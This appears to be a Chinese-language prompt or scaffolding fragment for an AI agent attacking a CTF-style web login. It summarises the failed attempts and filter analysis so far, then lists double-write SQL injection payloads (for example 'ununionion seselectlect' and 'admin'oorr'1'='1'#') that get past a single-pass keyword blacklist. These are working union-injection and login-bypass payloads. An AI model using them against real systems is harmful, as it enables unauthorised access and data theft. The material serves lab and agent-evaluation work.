# 改造后的“已知事实”段落（用真实失败日志生成）

```
[目标] http://172.17.0.13:12254/
[过滤器 1] 来自 step 3：tokens = select/union/flag/or/ro/where；语义 str_ireplace：单趟扫描、非重叠、替换为空、大小写不敏感；替换为空的单趟替换 ⇒ 双写可复原（oorr→or、seselectlect→select）
[候选注入点] POST http://172.17.0.13:12254/ 参数 username,password,submit（step 3）
[目标响应基线] 21c664605dbb/200/1829 ×4（step 3,5,7,20）；540da77ed361/200/303 ×1（step 1）；不同响应数 = 2
[停滞告警] 距离最近一次新的目标响应已经过去 26 步。继续改文件名、参数名、目录或扫描目标不会产生新证据；必须更换假设类别（例如从“找源码/找目录”切换到“构造能通过过滤的注入载荷”），或用 bypass_lab 求解 payload 后手工验证，或先做一次阳性对照证明入口会随输入变化。
[已试载荷]（新=产生了此前未出现的目标响应；重复=目标响应未变；- = 该动作无响应指纹）
  - step 26 run_command command=for p in "'oor'1'='1" "'||'1'='1" "'oor 1=1#" "admin'oor'1'='1" "'='"  → 本地/无指纹（-）
  - step 27 run_command command=for f in 'index.phps/../../../../etc/passwd' 'index.phps/..%2f..%2f..% → 本地/无指纹（-）
  - step 28 run_command command=for p in 'file=index.phps' 'source=index.phps' 'page=index.phps' 'view → 本地/无指纹（-）
  - step 29 run_command command=for p in 'file=index.phps' 'source=index.phps' 'page=index.phps' 'view → 本地/无指纹（-）
  - step 30 run_command command=for d in 'username=admin&password[]=x&submit=1' 'username[]=admin&pass → 本地/无指纹（-）
```

## bypass_lab 对本题求解（若 agent 在第 4 步调用它）

```
target : 1' union select 1,2,3#
黑名单 : select, union, flag, or, ro, where
候选 payload（过滤后等价）:
  1. 1' ununionion seselectlect 1,2,3#   ->   1' union select 1,2,3#
  2. 1' ununionion sselectelect 1,2,3#   ->   1' union select 1,2,3#
  3. 1' ununionion selselectect 1,2,3#   ->   1' union select 1,2,3#
  4. 1' ununionion seleselectct 1,2,3#   ->   1' union select 1,2,3#
提示: 直接把候选放进原请求参数（不要额外加引号或转义），并保留原有方法/编码/会话。
```

## 对 `admin'or'1'='1'#` 的求解（登录绕过）

```
target : admin'or'1'='1'#
黑名单 : select, union, flag, or, ro, where
候选 payload（过滤后等价）:
  1. admin'oorr'1'='1'#   ->   admin'or'1'='1'#
提示: 直接把候选放进原请求参数（不要额外加引号或转义），并保留原有方法/编码/会话。
```

## 验证历史里的错误 payload

```
payload : admin'oor'1'='1'#
过滤后  : admin'o'1'='1'#
被删词  : or
与 target 相比: 不等价（target = admin'or'1'='1'#）
```